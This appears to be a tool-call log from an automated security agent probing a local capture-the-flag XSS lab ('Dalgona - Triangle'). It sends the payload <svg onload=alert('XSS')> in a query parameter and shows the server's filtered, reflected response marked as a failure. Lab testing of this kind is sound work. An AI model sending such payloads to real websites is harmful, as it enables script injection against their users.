# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: probe_svg_onload_filter
- **Call ID**: 3KlZg9PKpEzCOK30c3vYIQchUtb

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<svg onload=alert('XSS')>
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32834/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32834/page)
[info] request packet (219 bytes):
GET /page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32834
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32834 is open
[info] dns: 188ns, connect: 231.661µs, server: 183.149572ms, total: 185.013197ms
[info] response: HTTP/1.0 200 OK (body size: 920)
[info] response packet [size:1075] saved to /home/djx/yakit-projects/temp/http-response-3554393237.txt
[info] response packet (1075 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 07:03:43 GMT
Content-Length: 920


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<svg onload=alert()>">
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
